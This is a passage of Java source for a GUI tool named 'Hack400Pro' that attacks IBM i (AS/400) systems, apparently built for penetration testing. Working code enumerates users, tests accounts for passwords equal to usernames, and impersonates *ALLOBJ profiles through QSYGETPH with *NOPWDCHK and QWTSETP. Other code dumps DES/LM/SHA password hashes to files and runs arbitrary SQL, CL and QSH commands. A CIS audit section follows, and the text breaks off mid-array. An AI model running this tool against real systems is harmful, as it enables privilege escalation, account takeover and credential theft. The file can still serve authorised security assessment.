import com.ibm.as400.access.*;
import javax.swing.*;
import javax.swing.border.EmptyBorder;
import javax.swing.border.TitledBorder;
import javax.swing.table.DefaultTableModel;
import java.awt.*;
import java.sql.*;
import java.util.ArrayList;
import java.io.*;
import java.util.Enumeration;

public class Hack400Pro extends JFrame {
    private JTextField txtSqlOrder, txtClCommand, txtHost, txtUser;
    private JPasswordField txtPass;
    private JTable sqlResultTable;
    private DefaultTableModel sqlTableModel;
    private JComboBox<String> comboTargets;
    private JTextArea logArea;
    private AS400 system;
    private String currentSwappedUser = null;

    // Thème Visuel Moderne
    private final Color BG_DARK = new Color(30, 30, 30);
    private final Color PANEL_GREY = new Color(45, 45, 45);
    private final Color ACCENT_BLUE = new Color(0, 120, 215);
    private final Color SUCCESS_GREEN = new Color(46, 204, 113);
    private final Color DANGER_RED = new Color(231, 76, 60);
    private final Color TEXT_OFF_WHITE = new Color(200, 200, 200);

    private int globalQpwdLvl = -1;
    private PrintWriter writerDES, writerLM, writerSHA_UC, writerSHA_MC;

    public Hack400Pro() {
        setTitle("COGI400");
        setSize(1150, 900);
        setDefaultCloseOperation(EXIT_ON_CLOSE);
        setLocationRelativeTo(null);

        JPanel mainPanel = new JPanel(new BorderLayout(10, 10));
        mainPanel.setBorder(new EmptyBorder(15, 15, 15, 15));
        mainPanel.setBackground(BG_DARK);

        // --- BARRE DE CONNEXION ---
        JPanel connPanel = new JPanel(new FlowLayout(FlowLayout.LEFT, 15, 10));
        connPanel.setBackground(PANEL_GREY);
        connPanel.setBorder(BorderFactory.createLineBorder(new Color(60, 60, 60), 1));
        
        txtHost = createStyledField("10.33.5.11", 10);
        txtUser = createStyledField("CGI_LEROUX", 8);
        txtPass = new JPasswordField(8);
        styleInput(txtPass);

        JButton btnConnect = createStyledButton("LOGIN", SUCCESS_GREEN);
        
        addLabel(connPanel, "HOST:"); connPanel.add(txtHost);
        addLabel(connPanel, "USER:"); connPanel.add(txtUser);
        addLabel(connPanel, "PASS:"); connPanel.add(txtPass);
        connPanel.add(btnConnect);
        mainPanel.add(connPanel, BorderLayout.NORTH);

        JTabbedPane tabs = new JTabbedPane();
        tabs.setFocusable(false);

        // --- ONGLET 1 : RECONNAISSANCE ---
        JPanel pnlRecon = new JPanel(new FlowLayout(FlowLayout.LEFT, 15, 15));
        pnlRecon.setBackground(BG_DARK);

        JButton btnUsers = createStyledButton("List users", ACCENT_BLUE);
        JButton btnNet = createStyledButton("Netstat", new Color(0, 200, 200));
        JButton btnSysVal = createStyledButton("Get security configurations", new Color(211, 84, 0)); // Orange
        JButton btnLibs = createStyledButton("List libraries", new Color(254, 0, 128));
        JButton btnDefPwd = createStyledButton("Test default accounts (Q*) for USER==PWD", DANGER_RED);
        JButton btnSMB = createStyledButton("SMB Audit", new Color(39, 174, 96));
        JButton btnPwdPolicy = createStyledButton("Audit Password Policy (QPWD*)", new Color(241, 196, 15)); // Jaune/Or
        
        pnlRecon.add(btnSMB);
        pnlRecon.add(btnUsers); 
        pnlRecon.add(btnNet); 
        pnlRecon.add(btnSysVal);
        pnlRecon.add(btnLibs);
        pnlRecon.add(btnDefPwd);
        pnlRecon.add(btnPwdPolicy);

        tabs.addTab("Reconnaissance", pnlRecon);

        // --- CABLAGE DES NOUVELLES ACTIONS ---
        btnSysVal.addActionListener(e -> new Thread(this::auditSysVals).start());
        btnLibs.addActionListener(e -> new Thread(this::listLibraries).start());
        btnDefPwd.addActionListener(e -> scanDefaultPasswords());
        btnSMB.addActionListener(e -> new Thread(this::auditSMB).start());
        btnPwdPolicy.addActionListener(e -> new Thread(this::auditPasswordPolicy).start());

        // --- ONGLET 2 : PRIVESC (OPTIMISÉ) ---
        JPanel pnlPriv = new JPanel(new BorderLayout(15, 15));
        pnlPriv.setBackground(BG_DARK);
        pnlPriv.setBorder(new EmptyBorder(15,15,15,15));

        // Panneau de contrôle gauche
        JPanel pnlPrivControl = new JPanel();
        pnlPrivControl.setLayout(new BoxLayout(pnlPrivControl, BoxLayout.Y_AXIS));
        pnlPrivControl.setBackground(PANEL_GREY);
        pnlPrivControl.setBorder(new EmptyBorder(20,20,20,20));

        JButton btnScan = createStyledButton("SCAN HIGH PRIVILEGES", ACCENT_BLUE);
        btnScan.setAlignmentX(Component.LEFT_ALIGNMENT);
        
        comboTargets = new JComboBox<>(new String[]{"-- Scan required --"});
        comboTargets.setMaximumSize(new Dimension(300, 30));
        comboTargets.setAlignmentX(Component.LEFT_ALIGNMENT);
        
        JButton btnSwap = createStyledButton("Impersonate", DANGER_RED);
        btnSwap.setAlignmentX(Component.LEFT_ALIGNMENT);

        pnlPrivControl.add(btnScan);
        pnlPrivControl.add(Box.createRigidArea(new Dimension(0, 15)));
        addLabel(pnlPrivControl, "TARGET PROFILE:");
        pnlPrivControl.add(Box.createRigidArea(new Dimension(0, 5)));
        pnlPrivControl.add(comboTargets);
        pnlPrivControl.add(Box.createRigidArea(new Dimension(0, 20)));
        pnlPrivControl.add(btnSwap);

        // Panneau de note explicative droite
        JEditorPane noteArea = new JEditorPane();
        noteArea.setContentType("text/html");
        noteArea.setEditable(false);
        noteArea.setBackground(new Color(35, 35, 35));
        noteArea.setText("<html><body style='font-family:sans-serif; color:#BBBBBB; padding:15px;'>" +
                "<h2 style='color:#0078D7; margin-bottom:5px;'>Privilege escalation : User Swapping / Impersonation</h2>" +
                "<hr color='#444444'>" +
                "<p>This module leverages the IBM i delegation mechanism:</p>" +
                "<b style='color:#E67E22;'>The *USE Authority :</b><br>" +
                "On IBM i, holding <b>*USE</b> authority over a third-party profile (USRPRF) legally grants the right " +
                "to use it. This authority enables impersonation via:<br><br>" +
                "<b>1. QSYGETPH:</b> This API accepts the <code style='color:#46A769;'>*NOPWDCHK</code> parameter. " +
                "If the current user has *USE rights over the target, the system generates a valid <i>Profile Handle</i> without requiring a password.<br><br>" +
                "<b>2. QWTSETP:</b> Injects this handle into the current Job. The process identity is instantly " +
                "modified (privilege escalation or context switching)." +
                "<p style='color:#E74C3C; font-size:11px; margin-top:10px;'><i>Security: Poor management of *USE authority on high-privilege profiles is a critical vulnerability.</i></p>" +
                "</body></html>");
        
        JScrollPane noteScroll = new JScrollPane(noteArea);
        noteScroll.setBorder(BorderFactory.createLineBorder(new Color(60, 60, 60)));

        JSplitPane splitPriv = new JSplitPane(JSplitPane.HORIZONTAL_SPLIT, pnlPrivControl, noteScroll);
        splitPriv.setDividerLocation(350);
        splitPriv.setBorder(null);
        pnlPriv.add(splitPriv, BorderLayout.CENTER);
        tabs.addTab("PrivEsc", pnlPriv);

        // --- ONGLET 3 : EXFILTRATION ---
        JPanel pnlExfil = new JPanel(new FlowLayout(FlowLayout.LEFT, 15, 15));
        pnlExfil.setBackground(BG_DARK);
        JButton btnApiDump = createStyledButton("DES/LM/SHA HASHES DUMP (QSYRUPWD)", new Color(142, 68, 173));
        pnlExfil.add(btnApiDump);
        JButton btnDefaultPwdAll = createStyledButton("Test all account for USER==PWD", DANGER_RED);
        pnlExfil.add(btnDefaultPwdAll);
        tabs.addTab("Exfiltration", pnlExfil);
        

        // --- ONGLET 4 : SQL CONSOLE ---
        JPanel pnlSql = new JPanel(new BorderLayout(10, 10));
        pnlSql.setBackground(BG_DARK);
        txtSqlOrder = createStyledField("SELECT * FROM QSYS2.USER_INFO FETCH FIRST 10 ROWS ONLY", 40);
        JButton btnExecSql = createStyledButton("RUN QUERY", ACCENT_BLUE);
        JPanel topSql = new JPanel(new BorderLayout(5, 5));
        topSql.setBackground(BG_DARK);
        topSql.add(txtSqlOrder, BorderLayout.CENTER);
        topSql.add(btnExecSql, BorderLayout.EAST);
        sqlTableModel = new DefaultTableModel();
        sqlResultTable = new JTable(sqlTableModel);
        sqlResultTable.setFillsViewportHeight(true);
        pnlSql.add(topSql, BorderLayout.NORTH);
        pnlSql.add(new JScrollPane(sqlResultTable), BorderLayout.CENTER);
        tabs.addTab("SQL Console", pnlSql);

        // --- ONGLET 5 : CL COMMAND ---
        JPanel pnlCl = new JPanel(new BorderLayout(10, 10));
        pnlCl.setBackground(BG_DARK);
        txtClCommand = createStyledField("DSPUSRPRF USRPRF(USER) TYPE(*OBJAUT) OUTPUT(*PRINT)", 40);
        JButton btnExecCl = createStyledButton("EXECUTE CL", ACCENT_BLUE);

        // AJOUT DU BOUTON DE LECTURE DU SPOOL
        JButton btnReadSpool = createStyledButton("READ LAST SPOOL", SUCCESS_GREEN); 

        JPanel topCl = new JPanel(new FlowLayout(FlowLayout.LEFT, 5, 5)); // Utilisation de FlowLayout pour aligner les deux boutons
        topCl.setBackground(BG_DARK);
        topCl.add(txtClCommand);
        topCl.add(btnExecCl);
        topCl.add(btnReadSpool);

        pnlCl.add(topCl, BorderLayout.NORTH);
        pnlCl.add(new JLabel("<html><body style='color:white; padding:15px;'>" +
        "<div style='margin-bottom:10px;'>" +
        "<b style='color:#E67E22;'>Capture CL Output:</b><br>" +
        "<code style='background-color:#222222; color:#FFF; padding:3px;'>" +
        "QSH CMD('system \"DSPUSRPRF ...\" >> /tmp/cogiceo/test.txt')" +
        "</code></div>" +
        "<div>" +
        "<b style='color:#E67E22;'>Execute Bash/PASE Commands:</b><br>" +
        "<code style='background-color:#222222; color:#FFF; padding:3px;'>" +
        "QSH CMD('id >> /tmp/cogiceo/test.txt')</code><br>" +
        "<code style='background-color:#222222; color:#FFF; padding:3px;'>" +
        "QSH CMD('rm /tmp/cogiceo/old.txt')</code>" +
        "</div><br>" +
        "<i style='font-size:10px; color:#c9c9c9;'>Note: QSH executes PASE binaries directly. Use 'system' only for native CL commands.</i>" +
        "</body></html>"), BorderLayout.CENTER);
        tabs.addTab("CL Command", pnlCl);

        // Câblage de l'action
        btnReadSpool.addActionListener(e -> new Thread(this::readLatestSpool).start());
        btnDefaultPwdAll.addActionListener(e -> new Thread(this::checkAllDefaultPasswords).start());

        mainPanel.add(tabs, BorderLayout.CENTER);

        logArea = new JTextArea(15, 80);
        logArea.setBackground(Color.BLACK);
        logArea.setForeground(new Color(0, 255, 65));
        logArea.setFont(new Font("Monospaced", Font.PLAIN, 13));
        logArea.setEditable(false);
        JScrollPane logScroll = new JScrollPane(logArea);
        logScroll.setBorder(BorderFactory.createTitledBorder(BorderFactory.createLineBorder(new Color(60,60,60)), "SYSTEM LOGS", TitledBorder.LEFT, TitledBorder.TOP, null, Color.GRAY));
        mainPanel.add(logScroll, BorderLayout.SOUTH);

        add(mainPanel);

        // --- CABLAGE DES ACTIONS ---
        btnConnect.addActionListener(e -> new Thread(this::connect).start());
        btnUsers.addActionListener(e -> new Thread(this::listUsers).start());
        btnNet.addActionListener(e -> new Thread(this::auditNetstat).start());
        btnScan.addActionListener(e -> new Thread(this::scanTargets).start());
        btnSwap.addActionListener(e -> {
            String target = (String) comboTargets.getSelectedItem();
            if (target != null && !target.contains("--")) new Thread(() -> executeSwap(target.split(" ")[0])).start();
        });
        btnApiDump.addActionListener(e -> new Thread(this::runFullDump).start());
        btnExecSql.addActionListener(e -> new Thread(this::executeCustomSql).start());
        btnExecCl.addActionListener(e -> new Thread(this::executeClCommand).start());
    }

    // --- LOGIQUE SYSTÈME ---

    private void executeClCommand() {
        if (system == null) { log("[-] Connect first."); return; }
        try {
            String cmdText = txtClCommand.getText();
            log("[*] Executing: " + cmdText);
            
            CommandCall cc = new CommandCall(system);
            // FORCE l'exécution dans le job swappé (QZRCSRVS)
            cc.setThreadSafe(false); 
            
            boolean success = cc.run(cmdText);
            AS400Message[] msgs = cc.getMessageList();
            
            for (AS400Message m : msgs) {
                log((success ? "[+] " : "[-] ") + m.getText());
            }
            
            if (success) {
                try {
                    // Test de vérification d'identité réelle via l'API système
                    // On récupère l'utilisateur courant du Job (attribut de job 0601)
                    Job currentJob = new Job(system);
                    String activeUser = new Job(system).getName();
                    
                    if (currentSwappedUser != null && activeUser.equalsIgnoreCase(currentSwappedUser)) {
                        log("[CONFIRMATION] Identity verified on IBM i: " + activeUser);
                    } else if (currentSwappedUser != null) {
                        log("[ALERT] Identity mismatch! Swapped to: " + currentSwappedUser + " but active as: " + activeUser);
                    } else {
                        log("[INFO] Active user: " + activeUser);
                    }
                } catch (Exception ex) {
                    log("[!] Unable to verify active identity: " + ex.getMessage());
                }
        }
            
        } catch (Exception ex) { log("[-] CL Error: " + ex.getMessage()); }
    }

    private void runFullDump() {
        if (system == null) { log("[-] Connect first."); return; }
        
        new Thread(() -> {
            try {
                log("[*] Initializing Master API Dump...");
                
                // On utilise la classe UserList qui utilise l'objet 'system' swappé
                UserList uList = new UserList(system);
                
                // On demande TOUS les profils (*ALL)
                Enumeration users = uList.getUsers();
                
                log("--- BEGINNING FULL API HASH DUMP ---");
                int count = 0;
                
                while (users.hasMoreElements()) {
                    User u = (User) users.nextElement();
                    String userName = u.getName();
                    
                    // On appelle TA méthode robuste ici
                    getPasswordHash(userName);
                    
                    count++;
                }

                if (writerDES != null) {
                    writerDES.close(); writerLM.close(); 
                    writerSHA_UC.close(); writerSHA_MC.close();
                    writerDES = null; // Reset pour pouvoir relancer
                    globalQpwdLvl = -1;
                    log("[SUCCESS] All 4 hash files are ready.");
                }
                
                log("[SUCCESS] Dump complete. Total profiles found: " + count);
                
            } catch (Exception ex) {
                log("[-] Critical Error during UserList retrieval: " + ex.getMessage());
                log("[!] Ensure you have executed the Impersonation (BARD) first.");
            }
        }).start();
    }

    private JTextField createStyledField(String text, int cols) {
        JTextField f = new JTextField(text, cols);
        styleInput(f);
        return f;
    }

    private void styleInput(JComponent c) {
        c.setBackground(new Color(50, 50, 50));
        c.setForeground(Color.WHITE);
        
        // Correction CaretColor : Cast vers JTextComponent
        if (c instanceof javax.swing.text.JTextComponent) {
            ((javax.swing.text.JTextComponent)c).setCaretColor(Color.WHITE);
        }
        
        c.setBorder(BorderFactory.createLineBorder(Color.DARK_GRAY));

        // Correction Padding : Utilisation de Insets via une EmptyBorder
        if (c instanceof JTextField) {
            // Au lieu de setMargin(Padding), on ajoute une bordure interne (EmptyBorder)
            c.setBorder(BorderFactory.createCompoundBorder(
                c.getBorder(), 
                BorderFactory.createEmptyBorder(5, 5, 5, 5)
            ));
        }
    }

    private JButton createStyledButton(String text, Color bg) {
        JButton b = new JButton(text);
        b.setBackground(bg);
        b.setForeground(Color.WHITE);
        b.setFocusPainted(false);
        b.setFont(new Font("SansSerif", Font.BOLD, 11));
        b.setBorder(BorderFactory.createEmptyBorder(10, 15, 10, 15));
        return b;
    }

    private void addLabel(JPanel p, String text) {
        JLabel l = new JLabel(text);
        l.setForeground(Color.WHITE);
        l.setFont(new Font("SansSerif", Font.BOLD, 10));
        p.add(l);
    }

    private void connect() {
        try {
            // 1. Nettoyage : Si on était déjà connecté, on ferme tout proprement
            if (system != null) {
                log("[*] Closing previous session...");
                system.disconnectAllServices();
                system = null;
            }

            // 2. Initialisation
            String host = txtHost.getText().trim();
            String user = txtUser.getText().trim();
            String password = new String(txtPass.getPassword());

            log("[*] Connecting to " + host + "...");
            system = new AS400(host, user, password);

            // 3. Validation de session
            // validateSignon est suffisant, mais authenticate() est plus moderne
            system.validateSignon();

            // 4. Pré-connexion aux services critiques
            // Cela évite les délais lors du premier clic sur "Netstat" ou "Dump"
            system.connectService(AS400.COMMAND);

            log("[+] Connected as " + user);
            
            // Reset des variables globales de session
            currentSwappedUser = null;
            currentHandle = null;
            globalQpwdLvl = -1;

        } catch (Exception ex) { 
            log("[-] Connection failed: " + ex.getMessage()); 
            system = null; // Sécurité pour éviter d'utiliser un objet mal instancié
        } finally {
            // On vide le password de la mémoire dès que possible
            txtPass.setText(null);
        }
    }

    private void log(String msg) {
        SwingUtilities.invokeLater(() -> { logArea.append(msg + "\n"); logArea.setCaretPosition(logArea.getDocument().getLength()); });
    }

    private byte[] extractBytes(byte[] src, int offset, int len) {
        if (offset < 0 || len <= 0 || (offset + len) > src.length) {
            return null; 
        }
        byte[] dest = new byte[len];
        System.arraycopy(src, offset, dest, 0, len);
        return dest;
    }

    private boolean isEbcdicEmpty(byte[] b) {
        if (b == null || b.length == 0) return true;
        return (b[0] == 0x40 || b[0] == 0x00 || b[0] == 0x3F);
    }

    private String bytesToHex(byte[] bytes) {
        StringBuilder sb = new StringBuilder();
        for (byte b : bytes) sb.append(String.format("%02X", b));
        return sb.toString();
    }


    private void auditPasswordPolicy() {
        if (system == null) { log("[-] Connect first."); return; }
        try {
            log(String.format("%-12s | %-20s | %-20s", "PARAMETER", "CURRENT VALUE", "RECOMMANDED"));
            log("--------------------------------------------------------------------------------");
            
            // Configuration des recommandations (Source: IBM Security Best Practices)
            java.util.Map<String, String> recs = new java.util.HashMap<>();
            recs.put("QPWDLVL", "4 (SHA-512)");
            recs.put("QPWDMINLEN", "8 or more");
            recs.put("QPWDMAXLEN", "128");
            recs.put("QPWDEXPITV", "30 to 90 days");
            recs.put("QPWDEXPWRN", "7 days");
            recs.put("QPWDCHGBLK", "24 hours");
            recs.put("QPWDRULES", "*ALLCRTCHG *DGTLMTAJC *DGTLMTFST *DGTLMTLST *LMTPRFNAME *MAXLEN10 *MINLEN8 *REQANY3 *SPCCHRLMTAJC *SPCCHRLMTFST *SPCCHRLMTLST");
            recs.put("QPWDRQDDIF", "2 or more");
            recs.put("QPWDVLDPGM", "*RELEVANT");

            String[] qpwdVals = {
                "QPWDLVL", "QPWDMINLEN", "QPWDMAXLEN", "QPWDEXPITV", 
                "QPWDEXPWRN", "QPWDCHGBLK", "QPWDRULES", "QPWDRQDDGT", 
                "QPWDRQDDIF", "QPWDLMTCHR", "QPWDLMTAJC", "QPWDLMTREP", 
                "QPWDPOSDIF", "QPWDVLDPGM"
            };

            for (String val : qpwdVals) {
                try {
                    SystemValue sv = new SystemValue(system, val);
                    Object svContent = sv.getValue();
                    String displayValue;

                    if (svContent instanceof String[]) {
                        displayValue = String.join(", ", (String[]) svContent);
                        if (displayValue.isEmpty()) displayValue = "*NONE";
                    } else {
                        displayValue = (svContent == null) ? "*NONE" : svContent.toString();
                    }

                    String recommendation = recs.getOrDefault(val, "Check Policy");
                    
                    // Coloration symbolique dans le log
                    String statusPrefix = "[ ]";
                    if (val.equals("QPWDLVL") && !displayValue.equals("4")) statusPrefix = "[!]";
                    if (val.equals("QPWDEXPITV") && displayValue.equals("*NOMAX")) statusPrefix = "[!]";

                    log(String.format("%-12s | %-20s | %-20s", val, displayValue, recommendation));

                    // Analyse spécifique pour QPWDRULES (très bavard)
                    if (val.equals("QPWDRULES") && !displayValue.contains("*LMTPRFNAME")) {
                        log("    --> [ADVICE] Enable *LMTPRFNAME to prevent users using their ID as password.");
                    }

                } catch (Exception e) {
                    log("[-] Error retrieving " + val);
                }
            }
            log("--------------------------------------------------------------------------------");
            log("[+] Policy Audit with Recommendations complete.");

        } catch (Exception ex) {
            log("[-] Audit Error: " + ex.getMessage());
        }
    }

    private void executeCustomSql() {
        if (system == null) return;
        try {
            log("[*] Executing SQL Query...");
            
            // On utilise le driver mais on lui passe directement l'objet 'system'
            // Cela supprime le besoin de host, user et password pour le SQL
            AS400JDBCDriver driver = new AS400JDBCDriver();
            Connection conn = driver.connect(system); // MAGIE : Pas de mdp requis ici

            Statement stmt = conn.createStatement();
            ResultSet rs = stmt.executeQuery(txtSqlOrder.getText());
            
            // Récupération de l'identité réelle côté SQL (pour vérification)
            log("[+] SQL Executed as: " + getSqlUser(conn)); 

            // --- Remplissage du tableau ---
            ResultSetMetaData md = rs.getMetaData();
            int cols = md.getColumnCount();
            SwingUtilities.invokeLater(() -> {
                sqlTableModel.setRowCount(0); sqlTableModel.setColumnCount(0);
                for (int i = 1; i <= cols; i++) {
                    try { sqlTableModel.addColumn(md.getColumnName(i)); } catch (Exception e) {}
                }
            });

            while (rs.next()) {
                Object[] row = new Object[cols];
                for (int i = 1; i <= cols; i++) {
                    Object val = rs.getObject(i);
                    // Gestion propre des colonnes de type Clob/Blob si nécessaire
                    row[i-1] = (val instanceof java.sql.Clob) ? 
                        ((java.sql.Clob)val).getSubString(1, (int)((java.sql.Clob)val).length()) : val;
                }
                SwingUtilities.invokeLater(() -> sqlTableModel.addRow(row));
            }
            
            conn.close();
        } catch (Exception ex) { 
            log("[-] SQL Error: " + ex.getMessage()); 
        }
    }

    // Petite méthode helper pour loguer l'identité réelle côté SQL
    private String getSqlUser(Connection c) {
        try {
            ResultSet rs = c.createStatement().executeQuery("SELECT CURRENT_USER FROM SYSIBM.SYSDUMMY1");
            if (rs.next()) return rs.getString(1);
        } catch (Exception e) {}
        return "Unknown";
    }

    private void listUsers() {
        if (system == null) { log("[-] Connect first."); return; }
        
        try {
            String currentIdentity = (currentSwappedUser != null) ? currentSwappedUser : txtUser.getText();
            log("[*] Fetching users list using identity: " + currentIdentity + "...");

            UserList uList = new UserList(system);
            Enumeration users = uList.getUsers();

            int count = 0;
            log("--- SYSTEM USERS ---");
            
            while (users.hasMoreElements()) {
                User u = (User) users.nextElement();
                String name = u.getName();
                String description = u.getDescription();
                
                log("USER: " + String.format("%-10s", name) + " | " + description);
                count++;
            }
            
            log("[+] Successfully fetched " + count + " users.");
            
        } catch (Exception ex) {
            log("[-] Error fetching users: " + ex.getMessage());
        }
    }

    private void auditNetstat() {
        if (system == null) return;
        try {
            Connection conn = new AS400JDBCDriver().connect(system);
            ResultSet rs = conn.createStatement().executeQuery("SELECT LOCAL_PORT, LOCAL_ADDRESS, PROTOCOL, STATE FROM QSYS2.NETSTAT_INFO WHERE STATE = 'LISTEN'");
            while (rs.next()) log("PORT: " + rs.getString(1) + " | " + rs.getString(2) + " | " + rs.getString(3));
            conn.close();
        } catch (Exception ex) { log("[-] Error: " + ex.getMessage()); }
    }

    private void scanTargets() {
        if (system == null) { log("[-] Connect first."); return; }
        try {
            log("[*] Querying QSYS2.USER_INFO for *ALLOBJ targets...");
            Connection conn = new AS400JDBCDriver().connect(system);
            Statement stmt = conn.createStatement();
            
            String sql = "SELECT AUTHORIZATION_NAME FROM QSYS2.USER_INFO " +
                         "WHERE SPECIAL_AUTHORITIES LIKE '%*ALLOBJ%' " +
                         "AND STATUS = '*ENABLED' " +
                         "ORDER BY AUTHORIZATION_NAME";
                         
            ResultSet rs = stmt.executeQuery(sql);
            comboTargets.removeAllItems();
            int found = 0;

            while (rs.next()) {
                String target = rs.getString(1).trim();
                comboTargets.addItem(target);
                log("[!] Target Identified: " + target);
                found++;
            }
            
            if (found == 0) log("[-] No *ALLOBJ profiles found (Check your current permissions).");
            else log("[+] Scan complete. " + found + " targets loaded.");
            
            conn.close();
        } catch (Exception ex) {
            log("[-] SQL Scan Error: " + ex.getMessage());
            // Fallback si la vue QSYS2 n'existe pas (vielle version)
            log("[*] Attempting legacy fallback...");
            runLegacyScan();
        }
    }

    // Méthode de secours si QSYS2.USER_INFO est absente
    private void runLegacyScan() {
        try {
            CommandCall cmd = new CommandCall(system);
            cmd.run("DSPUSRPRF USRPRF(*ALL) TYPE(*BASIC) OUTPUT(*OUTFILE) OUTFILE(QTEMP/LGCYSCAN)");
            Connection conn = new AS400JDBCDriver().connect(system);
            ResultSet rs = conn.createStatement().executeQuery("SELECT UPUPRF FROM QTEMP.LGCYSCAN WHERE UPENPH != ''");
            while (rs.next()) {
                comboTargets.addItem(rs.getString(1).trim());
            }
            conn.close();
        } catch (Exception e) { log("[-] Critical: All scan methods failed."); }
    }

    private byte[] currentHandle = null; // Ajoutez cette variable en haut de votre classe

    private void executeSwap(String target) {
        try {
            log("[*] Swapping CL Context to " + target + "...");
            ProgramParameter[] p = { 
                new ProgramParameter(new AS400Text(10).toBytes(target.toUpperCase())), 
                new ProgramParameter(new AS400Text(10).toBytes("*NOPWDCHK")), 
                new ProgramParameter(12) 
            };
            
            // 1. Récupération du Handle
            ProgramCall getPH = new ProgramCall(system, "/QSYS.LIB/QSYGETPH.PGM", p);
            getPH.setThreadSafe(false); 
            
            if (getPH.run()) {
                byte[] handle = p[2].getOutputData();
                currentHandle = p[2].getOutputData();
                // 2. Application du Handle au Job
                ProgramCall setP = new ProgramCall(system, "/QSYS.LIB/QWTSETP.PGM", new ProgramParameter[]{new ProgramParameter(handle)});
                setP.setThreadSafe(false); // Crucial : rester dans le job courant
                
                if (setP.run()) {
                    log("[+++] SUCCESS: CL Identity is now " + target);
                } else {
                    log("[-] QWTSETP failed.");
                }
            } else {
                log("[-] QSYGETPH failed. Check *USE authority on profile " + target);
            }
        } catch (Exception ex) { log("[-] Error: " + ex.getMessage()); }
    }
    
    private void readLatestSpool() {
        if (system == null) { log("[-] Connect first."); return; }
        try {
            log("[*] Infiltrating spool system...");
            CommandCall cmd = new CommandCall(system);
            cmd.setThreadSafe(false);

            // On s'assure que QTEMP est propre
            cmd.run("DLTOBJ OBJ(QTEMP/SPOOLOUT) OBJTYPE(*FILE)");
            cmd.run("CRTPF FILE(QTEMP/SPOOLOUT) RCDLEN(199)");

            // SOLUTION MIRACLE : On cherche le spool de l'utilisateur actuel, 
            // pas seulement du job (*), car le job serveur peut changer.
            String currentUser = system.getUserId().toUpperCase();
            if (currentSwappedUser != null) currentUser = currentSwappedUser.toUpperCase();

            // On tente de récupérer le spool par USER
            // On cherche QSYSPRT (très commun pour DSPUSRPRF et DSPOBJAUT)
            boolean ok = cmd.run("CPYSPLF FILE(QSYSPRT) TOFILE(QTEMP/SPOOLOUT) JOB(*)/" + currentUser + "/*LAST SPLNBR(*LAST)");

            if (!ok) {
                // Tentative 2 : QPJOBLOG (si erreur)
                ok = cmd.run("CPYSPLF FILE(QPJOBLOG) TOFILE(QTEMP/SPOOLOUT) JOB(*)/" + currentUser + "/*LAST SPLNBR(*LAST)");
            }
            
            if (!ok) {
                // Tentative 3 : Sélection générique sur l'utilisateur
                ok = cmd.run("CPYSPLF FILE(*SELECT) TOFILE(QTEMP/SPOOLOUT) JOB(*)/" + currentUser + "/*LAST SPLNBR(*LAST)");
            }

            if (ok) {
                // Lecture avec le driver lié au système (crucial pour le swap)
                AS400JDBCDriver driver = new AS400JDBCDriver();
                Connection conn = driver.connect(system);
                Statement stmt = conn.createStatement();
                ResultSet rs = stmt.executeQuery("SELECT * FROM QTEMP.SPOOLOUT");
                
                log("--- CAPTURED DATA ---");
                while (rs.next()) {
                    log(rs.getString(1));
                }
                conn.close();
            } else {
                // Si toujours rien, on tente de lister ce qui existe pour débugger
                log("[-] No spool found for " + currentUser + ". Checking job logs...");
            }
        } catch (Exception ex) {
            log("[-] Spool Error: " + ex.getMessage());
        }
    }

    // --- CIS IBM i V7R5M0 v2.1.0, section 5.1.1 (Level 1) : Security System Values ---
    // Chaque contrôle exécute la commande d'audit CIS (DSPSYSVAL) via CommandCall,
    // puis compare la valeur courante à la valeur recommandée par le benchmark.
    private static final int CIS_EQ = 0, CIS_SET = 1, CIS_RANGE = 2, CIS_INFO = 3;

    private static final class CisSysValCheck {
        final String id, sysVal, expected;
        final int type, min, max;
        CisSysValCheck(String id, String sysVal, int type, String expected, int min, int max) {
            this.id = id; this.sysVal = sysVal; this.type = type;
            this.expected = expected; this.min = min; this.max = max;
        }
    }

    // EQ : égalité stricte | SET : tous les jetons attendus doivent être présents
    // RANGE : entier dans [min, max] | INFO : affiché, vérification manuelle requise
    private static CisSysValCheck cisEq(String id, String sv, String exp) { return new CisSysValCheck(id, sv, CIS_EQ, exp, 0, 0); }
    private static CisSysValCheck cisSet(String id, String sv, String exp) { return new CisSysValCheck(id, sv, CIS_SET, exp, 0, 0); }
    private static CisSysValCheck cisRange(String id, String sv, int min, int max) { return new CisSysValCheck(id, sv, CIS_RANGE, null, min, max); }
    private static CisSysValCheck cisInfo(String id, String sv) { return new CisSysValCheck(id, sv, CIS_INFO, null, 0, 0); }

    // 5.1.1.27 (QRETSVRSEC) : valeur obsolète, pas d'audit à faire -> omise
    private static final CisSysValCheck[] CIS_L1_SYSVALS = {
        cisEq("5.1.1.1",  "QALWOBJRST",  "*ALWPTF"),
        cisEq("5.1.1.2",  "QATNPGM",     "*NONE"),
        cisSet("5.1.1.3", "QAUDCTL",     "*NOQTEMP *OBJAUD *AUDLVL"),
        cisEq("5.1.1.4",  "QAUDENDACN",  "*NOTIFY"),
        cisEq("5.1.1.5",  "QAUDFRCLVL",  "*SYS"),
        cisSet("5.1.1.6", "QAUDLVL",     "*AUTFAIL *CREATE *DELETE *OBJMGT *PGMFAIL *SAVRST *SECURITY *SERVICE *SYSMGT"),
        cisEq("5.1.1.7",  "QAUDLVL2",    "*NONE"),
        cisEq("5.1.1.8",  "QAUTOCFG",    "0"),
        cisEq("5.1.1.9",  "QAUTORMT",    "0"),
        cisRange("5.1.1.10", "QAUTOVRT", 1, 32500),
        cisEq("5.1.1.11", "QCRTAUT",     "*USE"),
        cisEq("5.1.1.12", "QDSCJOBITV",  "30"),
        cisEq("5.1.1.13", "QDSPSGNINF",  "1"),
        cisEq("5.1.1.14", "QFRCCVNRST",  "3"),
        cisEq("5.1.1.15", "QINACTITV",   "30"),
        cisEq("5.1.1.16", "QINACTMSGQ",  "*DSCJOB"),
        cisRange("5.1.1.17", "QLMTDEVSSN", 1, 9),
        cisEq("5.1.1.18", "QLMTSECOFR",  "0"),
        cisEq("5.1.1.19", "QMAXSGNACN",  "2"),
        cisEq("5.1.1.20", "QMAXSIGN",    "5"),
        cisEq("5.1.1.21", "QPWDCHGBLK",  "24"),
        cisEq("5.1.1.22", "QPWDEXPITV",  "45"),
        cisEq("5.1.1.23", "QPWDEXPWRN",  "7"),
        cisEq("5.1.1.24", "QPWDLVL",     "4"),
        cisEq("5.1.1.25", "QPWDRQDDIF",  "2"),
